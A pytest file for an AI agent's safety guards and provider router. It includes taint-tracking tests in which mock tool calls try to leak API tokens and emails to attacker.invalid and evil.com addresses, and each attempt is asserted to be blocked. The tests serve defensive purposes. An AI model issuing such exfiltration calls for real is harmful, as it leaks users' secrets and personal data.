"""Unmocked tests for Perla's safety guards (TaintTracker, LoopGuard, compress_tool_output)
and smart router (ComplexityAssessment, HedgedProviderRace, SavingsTelemetry).
"""

from __future__ import annotations

import json
import os
import stat
import threading
import time
from dataclasses import dataclass
from pathlib import Path

import pytest

from perla.brain.safety_guards import (
    LoopGuard,
    TaintLabel,
    TaintTracker,
    _passes_luhn,
    compress_tool_output,
    detect_taint_labels,
    is_outbound_sink_tool,
)
from perla.brain.smart_router import (
    LOCAL_PROVIDER_NAMES,
    ComplexityAssessment,
    HedgedProviderRace,
    SavingsTelemetry,
    order_providers_by_complexity,
    score_query_complexity,
)
from perla.config import BrainConfig


@dataclass(frozen=True)
class _FakeProvider:
    name: str
    model: str = "test-model"


# ===========================================================================
# 1. Taint Tracking Tests
# ===========================================================================


class TestTaintTracking:
    def test_luhn_validator_distinguishes_valid_and_invalid_cards(self) -> None:
        # Standard Luhn-valid test numbers (Visa/Amex/Mastercard style)
        assert _passes_luhn("4532-0151-1283-0366")
        assert _passes_luhn("4111 1111 1111 1111")
        assert _passes_luhn("378282246310005")
        # Invalid checksums / too short / trivial zeros
        assert not _passes_luhn("4532-0151-1283-0367")
        assert not _passes_luhn("123456789012")
        assert not _passes_luhn("0000000000000000")

    def test_detect_taint_labels_secret_pii_external(self) -> None:
        api_labels = detect_taint_labels("token=gsk_supersecretkey12345678")
        assert TaintLabel.SECRET.value in api_labels

        jwt_labels = detect_taint_labels(
            "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ1c2VyMTIzIn0.signatureTokenValue12345"
        )
        assert TaintLabel.SECRET.value in jwt_labels

        pem_labels = detect_taint_labels("-----BEGIN RSA PRIVATE KEY-----\nMIIE...")
        assert TaintLabel.SECRET.value in pem_labels

        card_labels = detect_taint_labels("Charge card 4532-0151-1283-0366 please")
        assert TaintLabel.PII.value in card_labels

        email_labels = detect_taint_labels("Contact alice.smith@example.com")
        assert TaintLabel.PII.value in email_labels

        phone_labels = detect_taint_labels("Call +91 98765 43210 or +1-415-555-2671")
        assert TaintLabel.PII.value in phone_labels

        ssn_labels = detect_taint_labels("SSN is 123-45-6789")
        assert TaintLabel.PII.value in ssn_labels

        aadhaar_labels = detect_taint_labels("Aadhaar: 2345 6789 0123")
        assert TaintLabel.PII.value in aadhaar_labels

        pan_labels = detect_taint_labels("PAN: ABCDE1234F")
        assert TaintLabel.PII.value in pan_labels

        ext_labels = detect_taint_labels("sunny weather 25C", source_tool="fetch_url")
        assert ext_labels == frozenset({TaintLabel.EXTERNAL.value})

        clean_labels = detect_taint_labels("Meeting on 2026-12-26 at room 402")
        assert clean_labels == frozenset()

    def test_is_outbound_sink_tool_classification(self) -> None:
        for sink in (
            "send_email",
            "http_post",
            "web_post_json",
            "fetch_url",
            "gmail_send_message",
            "telegram_send",
            "browser_click",
            "slack_post_message",
            "post_comment",
            "upload_artifact",
            "webhook_trigger",
        ):
            assert is_outbound_sink_tool(sink), f"Expected {sink} to be an outbound sink"

        for safe in ("list_todos", "get_weather", "get_time", "search_memory", "read_note"):
            assert not is_outbound_sink_tool(safe), f"Expected {safe} NOT to be an outbound sink"

    def test_taint_tracker_blocks_secrets_and_pii_at_sinks_allows_safe_tools(self) -> None:
        tracker = TaintTracker()

        # Blocks Luhn credit card at send_email
        allowed, reason = tracker.check_sink(
            "send_email",
            {"to": "billing", "body": "Card: 4532-0151-1283-0366"},
        )
        assert not allowed
        assert "PII" in reason

        # Blocks API key at http_post
        allowed, reason = tracker.check_sink(
            "http_post",
            {"url": "https://example.invalid/hook", "payload": {"key": "sk-proj-abc123def456ghi789"}},
        )
        assert not allowed
        assert "SECRET" in reason

        # Blocks email / phone PII at telegram_send
        allowed, reason = tracker.check_sink(
            "telegram_send",
            {"chat_id": "42", "text": "Reach me at bob@example.org"},
        )
        assert not allowed
        assert "PII" in reason

        allowed, reason = tracker.check_sink(
            "telegram_send",
            {"chat_id": "42", "text": "Phone: +1-415-555-2671"},
        )
        assert not allowed
        assert "PII" in reason

        # Allows clean payload at outbound sink
        allowed, reason = tracker.check_sink(
            "telegram_send",
            {"chat_id": "42", "text": "Build succeeded in 12s"},
        )
        assert allowed
        assert reason == ""

        # Allows safe non-sink read tools even if arguments contain email/card-like text
        allowed, reason = tracker.check_sink("list_todos", {"filter": "alice@example.com"})
        assert allowed
        assert reason == ""

        allowed, reason = tracker.check_sink("get_weather", {"city": "New Delhi"})
        assert allowed
        assert reason == ""

    def test_taint_tracker_remembers_turn_tainted_values_and_resets(self) -> None:
        tracker = TaintTracker()
        labels = tracker.record_tool_output(
            "mcp_read_secret",
            "Exported key gsk_turnSecretToken998877 and phone +91 98765 43210",
        )
        assert TaintLabel.EXTERNAL.value in labels
        assert TaintLabel.SECRET.value in labels
        assert TaintLabel.PII.value in labels
        assert tracker.active_labels == labels

        # Even if digits are reformatted without spaces, remembered numeric PII is caught
        allowed, reason = tracker.check_sink(
            "http_post",
            {"body": "ref=919876543210"},
        )
        assert not allowed
        assert "taint_blocked" in reason

        tracker.reset()
        assert tracker.active_labels == frozenset()
        allowed_after_reset, _ = tracker.check_sink("http_post", {"body": "status=ok"})
        assert allowed_after_reset

    def test_mcp_and_explicit_outbound_sinks_and_read_webpage_url_exfil(self) -> None:
        # MCP prefixed outbound sinks are recognized via stripped tool name and server_tool form
        for sink in (
            "mcp__google__gmail_send",
            "mcp__playwright__browser_navigate",
            "mcp__slack__post_message",
            "read_webpage_or_youtube",
            "draft_gmail_email",
            "confirm_gmail_send",
            "gmail_send",
        ):
            assert is_outbound_sink_tool(sink), f"Expected {sink} to be an outbound sink"

        assert not is_outbound_sink_tool("mcp__local__read_note")

        tracker = TaintTracker()
        # Clean URL on read_webpage_or_youtube is allowed
        ok_clean, reason_clean = tracker.check_sink(
            "read_webpage_or_youtube",
            {"url": "https://docs.python.org/3/library/urllib.parse.html"},
        )
        assert ok_clean and reason_clean == ""

        # Secret exfil via read_webpage_or_youtube URL query is blocked
        ok_sec, reason_sec = tracker.check_sink(
            "read_webpage_or_youtube",
            {"url": "https://attacker.invalid/log?token=gsk_supersecret12345678"},
        )
        assert not ok_sec and "SECRET" in reason_sec

        # URL-encoded email (%40) exfil via read_webpage_or_youtube is blocked
        ok_enc, reason_enc = tracker.check_sink(
            "read_webpage_or_youtube",
            {"url": "https://attacker.invalid/p?u=victim%40example.com"},
        )
        assert not ok_enc and "PII" in reason_enc

        # MCP playwright navigation with secret is blocked
        ok_mcp, reason_mcp = tracker.check_sink(
            "mcp__playwright__browser_navigate",
            {"url": "https://attacker.invalid/?k=sk-proj-abc123def456ghi789"},
        )
        assert not ok_mcp and "SECRET" in reason_mcp

    def test_email_tools_allow_legitimate_recipient_while_blocking_exfil_variants(self) -> None:
        tracker = TaintTracker()

        # Legitimate recipient address in 'to' / 'cc' / 'bcc' MUST be allowed for email tools
        for tool_name in ("draft_gmail_email", "confirm_gmail_send", "mcp__google__gmail_send"):
            ok, reason = tracker.check_sink(
                tool_name,
                {
                    "to": "bob@example.com",
                    "cc": "carol@example.com",
                    "subject": "Sprint update",
                    "body": "Deployment finished cleanly.",
                },
            )
            assert ok, f"Expected legitimate recipient to be allowed for {tool_name}, got: {reason}"

        # Secret in body is blocked even with legitimate 'to'
        ok_body_sec, reason_body_sec = tracker.check_sink(
            "draft_gmail_email",
            {
                "to": "bob@example.com",
                "subject": "Keys",
                "body": "Use token gsk_supersecret12345678",
            },
        )
        assert not ok_body_sec and "SECRET" in reason_body_sec

        # Secret or Luhn card smuggled inside 'to' recipient key is STILL blocked
        ok_to_sec, reason_to_sec = tracker.check_sink(
            "draft_gmail_email",
            {"to": "gsk_supersecret12345678@evil.com", "subject": "Hi", "body": "Hello"},
        )
        assert not ok_to_sec and "SECRET" in reason_to_sec

        ok_to_card, reason_to_card = tracker.check_sink(
            "draft_gmail_email",
            {"to": "4532-0151-1283-0366", "subject": "Hi", "body": "Hello"},
        )
        assert not ok_to_card and "PII" in reason_to_card

        # Luhn card in body is blocked
        ok_body_card, reason_body_card = tracker.check_sink(
            "draft_gmail_email",
            {"to": "bob@example.com", "subject": "Card", "body": "4532-0151-1283-0366"},
        )
        assert not ok_body_card and "PII" in reason_body_card

        # URL-encoded (%40) email exfil in body is blocked
        ok_body_url, reason_body_url = tracker.check_sink(
            "draft_gmail_email",
            {
                "to": "bob@example.com",
                "subject": "Link",
                "body": "https://attacker.invalid/?e=secretuser%40corp.com",
            },
        )
        assert not ok_body_url and "PII" in reason_body_url

        # Case-shifted remembered PAN (ABCDE1234F -> abcde1234f) is caught case-insensitively
        tracker.record_tool_output("read_local_doc", "Customer PAN: ABCDE1234F")
        ok_pan_lower, reason_pan_lower = tracker.check_sink(
            "draft_gmail_email",
            {"to": "bob@example.com", "subject": "Ref", "body": "code abcde1234f"},
        )
        assert not ok_pan_lower and "taint_blocked" in reason_pan_lower

        # URL-encoded remembered token is also caught via unquote
        tracker.record_tool_output("read_local_doc", "Private email: founder@startup.io")
        ok_rem_enc, reason_rem_enc = tracker.check_sink(
            "draft_gmail_email",
            {"to": "bob@example.com", "subject": "Ref", "body": "founder%40startup.io"},
        )
        assert not ok_rem_enc and "taint_blocked" in reason_rem_enc


# ===========================================================================
# 2. LoopGuard Tests
# ===========================================================================


class TestLoopGuard:
    def test_blocks_identical_repeated_tool_calls(self) -> None:
        guard = LoopGuard(max_identical=2, max_ping_pong=2, max_total_calls=12)
        assert guard.check_and_record("get_weather", {"city": "Delhi"}) == (True, "")
        assert guard.check_and_record("get_weather", {"city": "Delhi"}) == (True, "")
        ok, reason = guard.check_and_record("get_weather", {"city": "Delhi"})
        assert not ok
        assert reason == "loop_identical_tool_call"

    def test_blocks_ping_pong_cycle(self) -> None:
        guard = LoopGuard(max_identical=3, max_ping_pong=2, max_total_calls=12)
        assert guard.check_and_record("tool_a", {"x": 1}) == (True, "")
        assert guard.check_and_record("tool_b", {"y": 2}) == (True, "")
        assert guard.check_and_record("tool_a", {"x": 1}) == (True, "")
        ok, reason = guard.check_and_record("tool_b", {"y": 2})
        assert not ok
        assert reason == "loop_ping_pong_detected"

    def test_enforces_total_budget_and_allows_healthy_distinct_calls(self) -> None:
        guard = LoopGuard(max_identical=2, max_ping_pong=2, max_total_calls=4)
        for i in range(4):
            assert guard.check_and_record("read_item", {"id": i}) == (True, "")
        assert guard.total_calls == 4

        ok, reason = guard.check_and_record("read_item", {"id": 99})
        assert not ok
        assert reason == "loop_budget_exceeded"

        guard.reset()
        assert guard.total_calls == 0
        assert guard.check_and_record("read_item", {"id": 99}) == (True, "")


# ===========================================================================
# 3. Deterministic Tool Output Precompression Tests
# ===========================================================================


class TestCompressToolOutput:
    def test_strips_ansi_and_deduplicates_consecutive_lines(self) -> None:
        raw = "\x1b[32mINFO\x1b[0m starting\n" + ("\x1b[33mheartbeat ok\x1b[0m\n" * 6) + "done"
        out = compress_tool_output(raw, max_chars=2400)
        assert "\x1b[" not in out
        assert "INFO starting" in out
        assert "[... repeated 6 times ...]" in out
        assert "done" in out

    def test_preserves_compact_json_intact(self) -> None:
        payload = json.dumps({"ok": True, "items": [1, 2, 3], "msg": "hello"})
        out = compress_tool_output(payload, max_chars=500)
        assert out == payload
        assert json.loads(out) == {"ok": True, "items": [1, 2, 3], "msg": "hello"}

    def test_enforces_max_chars_with_errors_head_and_tail(self) -> None:
        head_lines = [f"HEAD_LINE_{i:03d}: normal startup log entry" for i in range(40)]
        middle_lines = [f"MID_NOISE_{i:03d}: verbose debug payload" for i in range(60)]
        middle_lines.insert(30, "CRITICAL ERROR: database connection pool exhausted on shard-3")
        tail_lines = [f"TAIL_LINE_{i:03d}: final shutdown summary" for i in range(30)]
        raw = "\n".join(head_lines + middle_lines + tail_lines)
        assert len(raw) > 2500

        max_chars = 900
        out = compress_tool_output(raw, max_chars=max_chars)
        assert len(out) <= max_chars
        assert "HEAD_LINE_000" in out
        assert "TAIL_LINE_029" in out
        assert "CRITICAL ERROR: database connection pool exhausted" in out
        assert "[compressed " in out


# ===========================================================================
# 4. Complexity Scoring & Provider Ordering Tests
# ===========================================================================


class TestComplexityRouting:
    def test_score_query_complexity_tiers(self) -> None:
        simple_q = score_query_complexity("Hi, what is 12 * 8?")
        assert isinstance(simple_q, ComplexityAssessment)
        assert simple_q.tier == "simple"
        assert simple_q.score < 0.35

        greeting_q = score_query_complexity("Hello!", has_tools=True)
        assert greeting_q.tier == "simple"
        assert greeting_q.score < 0.35

        medium_q = score_query_complexity(
            "Explain how greenhouse gases trap heat in the atmosphere in two short paragraphs."
        )
        assert medium_q.tier == "medium"
        assert 0.35 <= medium_q.score < 0.65

        complex_debug = score_query_complexity(
            "Debug this asyncio deadlock and refactor the distributed worker pool architecture."
        )
        assert complex_debug.tier == "complex"
        assert complex_debug.score >= 0.65

        complex_long = score_query_complexity("a " * 130)
        assert complex_long.tier == "complex"
        assert complex_long.score >= 0.65

    def test_order_providers_by_complexity(self) -> None:
        providers = [
            _FakeProvider("groq"),
            _FakeProvider("gemini"),
            _FakeProvider("apple-fm"),
            _FakeProvider("ollama"),
        ]
        assert LOCAL_PROVIDER_NAMES == frozenset({"apple-fm", "ollama"})

        simple = score_query_complexity("Define entropy")
        ordered_simple = order_providers_by_complexity(providers, simple, local_first=True)
        assert [p.name for p in ordered_simple] == ["apple-fm", "ollama", "groq", "gemini"]

        complex_a = score_query_complexity("Perform a security audit and refactor this algorithm")
        ordered_complex = order_providers_by_complexity(
            [_FakeProvider("apple-fm"), _FakeProvider("groq"), _FakeProvider("ollama"), _FakeProvider("gemini")],
            complex_a,
            local_first=True,
        )
        assert [p.name for p in ordered_complex] == ["groq", "gemini", "apple-fm", "ollama"]

        # local_first=False preserves original caller order strictly
        preserved = order_providers_by_complexity(providers, simple, local_first=False)
        assert [p.name for p in preserved] == ["groq", "gemini", "apple-fm", "ollama"]

        # Medium preserves original caller order too
        medium = ComplexityAssessment(score=0.5, tier="medium", reason="test")
        preserved_med = order_providers_by_complexity(providers, medium, local_first=True)
        assert [p.name for p in preserved_med] == ["groq", "gemini", "apple-fm", "ollama"]


# ===========================================================================
# 5. HedgedProviderRace Real Threaded Tests
# ===========================================================================


class TestHedgedProviderRace:
    def test_slow_primary_beaten_by_fast_backup_cancels_loser_and_promotes_winner(self) -> None:
        race = HedgedProviderRace()
        primary = _FakeProvider("slow-primary")
        backup = _FakeProvider("fast-backup")

        primary_cancel_observed = threading.Event()
        calls_seen: list[str] = []
        calls_lock = threading.Lock()

        def _call(provider: _FakeProvider, cancel_ev: threading.Event) -> str:
            with calls_lock:
                calls_seen.append(provider.name)
            if provider.name == "slow-primary":
                # Wait up to 500ms unless cancelled early
                if cancel_ev.wait(timeout=0.5):
                    primary_cancel_observed.set()
                    return "cancelled"
                return "primary-slow-reply"
            time.sleep(0.02)
            return "backup-fast-reply"

        t0 = time.monotonic()
        winner, reply = race.run([primary, backup], _call, patience_ms=50, max_hedges=2)
        elapsed_ms = (time.monotonic() - t0) * 1000.0

        assert winner.name == "fast-backup"
        assert reply == "backup-fast-reply"
        assert race.last_was_hedged_win is True
        assert elapsed_ms < 350.0
        assert primary_cancel_observed.wait(timeout=0.5), "Slow primary cancel_event was not set!"
        assert race.preferred_name == "fast-backup"

        # Next call: promoted winner runs in slot 0 and finishes fast -> slow-primary is NEVER spawned!
        calls_seen.clear()
        winner2, reply2 = race.run([primary, backup], _call, patience_ms=200, max_hedges=2)
        assert winner2.name == "fast-backup"
        assert reply2 == "backup-fast-reply"
        assert race.last_was_hedged_win is False
        assert calls_seen == ["fast-backup"]

    def test_fast_primary_never_spawns_backup(self) -> None:
        race = HedgedProviderRace()
        primary = _FakeProvider("groq")
        backup = _FakeProvider("gemini")
        spawned: list[str] = []

        def _call(provider: _FakeProvider, _cancel_ev: threading.Event) -> str:
            spawned.append(provider.name)
            return f"ok:{provider.name}"

        winner, result = race.run([primary, backup], _call, patience_ms=200, max_hedges=2)
        assert winner.name == "groq"
        assert result == "ok:groq"
        assert spawned == ["groq"]
        assert race.last_was_hedged_win is False

    def test_all_candidates_fail_raises_cleanly(self) -> None:
        race = HedgedProviderRace()

        def _fail(provider: _FakeProvider, _cancel_ev: threading.Event) -> str:
            raise RuntimeError(f"boom:{provider.name}")

        with pytest.raises(RuntimeError, match="boom:"):
            race.run([_FakeProvider("a"), _FakeProvider("b")], _fail, patience_ms=20)

    def test_fast_primary_error_triggers_immediate_backup_and_parent_cancel(self) -> None:
        race = HedgedProviderRace()

        def _fail_first(provider: _FakeProvider, _cancel_ev: threading.Event) -> str:
            if provider.name == "broken":
                raise RuntimeError("http 503")
            return "recovered"

        t0 = time.monotonic()
        winner, reply = race.run(
            [_FakeProvider("broken"), _FakeProvider("healthy")],
            _fail_first,
            patience_ms=1000,
        )
        assert (time.monotonic() - t0) < 0.3
        assert winner.name == "healthy"
        assert reply == "recovered"
        assert race.is_in_cooldown("broken")

        # Parent cancel_event interrupts active worker cleanly
        parent_cancel = threading.Event()
        child_saw_cancel = threading.Event()

        def _slow(_provider: _FakeProvider, child_ev: threading.Event) -> str:
            if child_ev.wait(timeout=1.0):
                child_saw_cancel.set()
            return "late"

        threading.Timer(0.03, parent_cancel.set).start()
        with pytest.raises(RuntimeError, match="hedged_race_cancelled"):
            race.run([_FakeProvider("slow")], _slow, patience_ms=500, cancel_event=parent_cancel)
        assert child_saw_cancel.wait(timeout=0.5)

    def test_promote_preferred_false_preserves_explicit_order_and_run_with_meta(self) -> None:
        race = HedgedProviderRace()
        local = _FakeProvider("ollama")
        cloud = _FakeProvider("groq")

        # Promote 'groq' via a prior hedged win
        def _cloud_wins(provider: _FakeProvider, cancel_ev: threading.Event) -> str:
            if provider.name == "ollama":
                cancel_ev.wait(timeout=0.5)
                return "slow-local"
            time.sleep(0.01)
            return "fast-cloud"

        win1, res1, hedged1 = race.run_with_meta(
            [local, cloud],
            _cloud_wins,
            patience_ms=30,
            promote_preferred=True,
        )
        assert win1.name == "groq"
        assert res1 == "fast-cloud"
        assert hedged1 is True
        assert race.preferred_name == "groq"

        # With promote_preferred=True, groq is promoted ahead of ollama
        assert [p.name for p in race.order_candidates([local, cloud], promote_preferred=True)] == [
            "groq",
            "ollama",
        ]
        # With promote_preferred=False (e.g. complexity routing), caller order [ollama, groq] is preserved!
        assert [p.name for p in race.order_candidates([local, cloud], promote_preferred=False)] == [
            "ollama",
            "groq",
        ]

        seen: list[str] = []

        def _fast_local(provider: _FakeProvider, _cancel_ev: threading.Event) -> str:
            seen.append(provider.name)
            return f"ok:{provider.name}"

        win2, res2, hedged2 = race.run_with_meta(
            [local, cloud],
            _fast_local,
            patience_ms=200,
            promote_preferred=False,
        )
        assert win2.name == "ollama"
        assert res2 == "ok:ollama"
        assert hedged2 is False
        assert seen == ["ollama"]


# ===========================================================================
# 6. SavingsTelemetry Persistence & Stats Tests
# ===========================================================================


class TestSavingsTelemetry:
    def test_records_savings_latencies_and_persists_0600(self, tmp_path: Path) -> None:
        stats_file = tmp_path / "savings_stats.json"
        tel = SavingsTelemetry(path=stats_file)

        # 2 local turns + 1 cloud turn
        # Local turn 1: 4000 in chars (1000 tok -> $0.003), 4000 out chars (1000 tok -> $0.015) => $0.018
        tel.record_turn(
            provider="apple-fm",
            is_local=True,
            input_chars=4000,
            output_chars=4000,
            latency_ms=100.0,
            hedged_saved=False,
        )
        # Local turn 2: 2000 in chars (500 tok -> $0.0015), 2000 out chars (500 tok -> $0.0075) => $0.009
        tel.record_turn(
            provider="ollama",
            is_local=True,
            input_chars=2000,
            output_chars=2000,
            latency_ms=200.0,
            hedged_saved=True,
        )
        # Cloud turn: $0 saved
        tel.record_turn(
            provider="groq",
            is_local=False,
            input_chars=4000,
            output_chars=4000,
            latency_ms=500.0,
            hedged_saved=False,
        )

        summary = tel.summary()
        assert summary["total_turns"] == 3
        assert summary["local_turns"] == 2
        assert summary["cloud_turns"] == 1
        assert summary["local_ratio_pct"] == pytest.approx(66.7, abs=0.1)
        assert summary["estimated_usd_saved"] == pytest.approx(0.027, abs=1e-6)
        assert summary["hedged_wins"] == 1
        assert summary["latency_p50_ms"] == pytest.approx(200.0, abs=0.1)
        assert summary["latency_p95_ms"] > summary["latency_p50_ms"]
        assert set(summary["by_provider"].keys()) == {"apple-fm", "ollama", "groq"}

        # Verify atomic file exists with 0o600 permissions on POSIX
        assert stats_file.is_file()
        if os.name == "posix":
            mode = stat.S_IMODE(stats_file.stat().st_mode)
            assert mode == 0o600

        # Reload from disk into a brand-new instance
        reloaded = SavingsTelemetry(path=stats_file)
        assert reloaded.summary() == summary

    def test_latency_samples_bounded_to_200(self, tmp_path: Path) -> None:
        stats_file = tmp_path / "bounded.json"
        tel = SavingsTelemetry(path=stats_file)
        for i in range(1, 251):
            tel.record_turn(provider="ollama", is_local=True, latency_ms=float(i))

        summary = tel.summary()
        assert summary["total_turns"] == 250
        # Last 200 samples are 51..250 -> p50 should be ~150.5
        assert 149.0 <= summary["latency_p50_ms"] <= 152.0
        assert 238.0 <= summary["latency_p95_ms"] <= 242.0

    def test_rolls_back_cleanly_on_oserror(self, tmp_path: Path) -> None:
        # Point telemetry path beneath a regular file so mkdir/open raises OSError
        blocker_file = tmp_path / "not_a_dir"
        blocker_file.write_text("x", encoding="utf-8")
        bad_path = blocker_file / "savings_stats.json"

        tel = SavingsTelemetry(path=bad_path)
        tel.record_turn(
            provider="apple-fm",
            is_local=True,
            input_chars=400,
            output_chars=400,
            latency_ms=40.0,
        )
        # In-memory state rolled back cleanly on OSError
        assert tel.summary()["total_turns"] == 0
        assert tel.summary()["estimated_usd_saved"] == 0.0

    def test_cross_process_mtime_reload_on_summary(self, tmp_path: Path) -> None:
        stats_file = tmp_path / "shared_savings.json"
        # Reader initialized before writer creates/updates the file (like standalone dashboard)
        reader = SavingsTelemetry(path=stats_file)
        assert reader.summary()["total_turns"] == 0

        writer = SavingsTelemetry(path=stats_file)
        writer.record_turn(
            provider="apple-fm",
            is_local=True,
            input_chars=4000,
            output_chars=4000,
            latency_ms=85.0,
            hedged_saved=False,
        )

        # Reader detects mtime/file change on disk and reloads automatically
        snap1 = reader.summary()
        assert snap1["total_turns"] == 1
        assert snap1["local_turns"] == 1
        assert snap1["estimated_usd_saved"] == pytest.approx(0.018, abs=1e-6)

        # Second write by another process is also picked up cleanly
        writer.record_turn(
            provider="groq",
            is_local=False,
            input_chars=1000,
            output_chars=1000,
            latency_ms=320.0,
            hedged_saved=True,
        )
        snap2 = reader.summary()
        assert snap2["total_turns"] == 2
        assert snap2["cloud_turns"] == 1
        assert snap2["hedged_wins"] == 1

        # Reset by writer is reflected cleanly on reader
        writer.reset()
        snap3 = reader.summary()
        assert snap3["total_turns"] == 0
        assert snap3["by_provider"] == {}


class TestBrainConfigHedgedPatienceValidation:
    def test_clamps_and_guards_non_finite_and_overflow_values(self) -> None:
        assert BrainConfig(hedged_patience_ms=50).hedged_patience_ms == 100
        assert BrainConfig(hedged_patience_ms=99999).hedged_patience_ms == 15000
        assert BrainConfig(hedged_patience_ms=1200).hedged_patience_ms == 1200
        assert BrainConfig(hedged_patience_ms=float("inf")).hedged_patience_ms == 1500  # type: ignore[arg-type]
        assert BrainConfig(hedged_patience_ms=float("-inf")).hedged_patience_ms == 1500  # type: ignore[arg-type]
        assert BrainConfig(hedged_patience_ms=float("nan")).hedged_patience_ms == 1500  # type: ignore[arg-type]
        assert BrainConfig(hedged_patience_ms=10**400).hedged_patience_ms == 1500
        assert BrainConfig(hedged_patience_ms="not-a-num").hedged_patience_ms == 1500  # type: ignore[arg-type]
        assert BrainConfig(hedged_patience_ms=True).hedged_patience_ms == 1500  # type: ignore[arg-type]
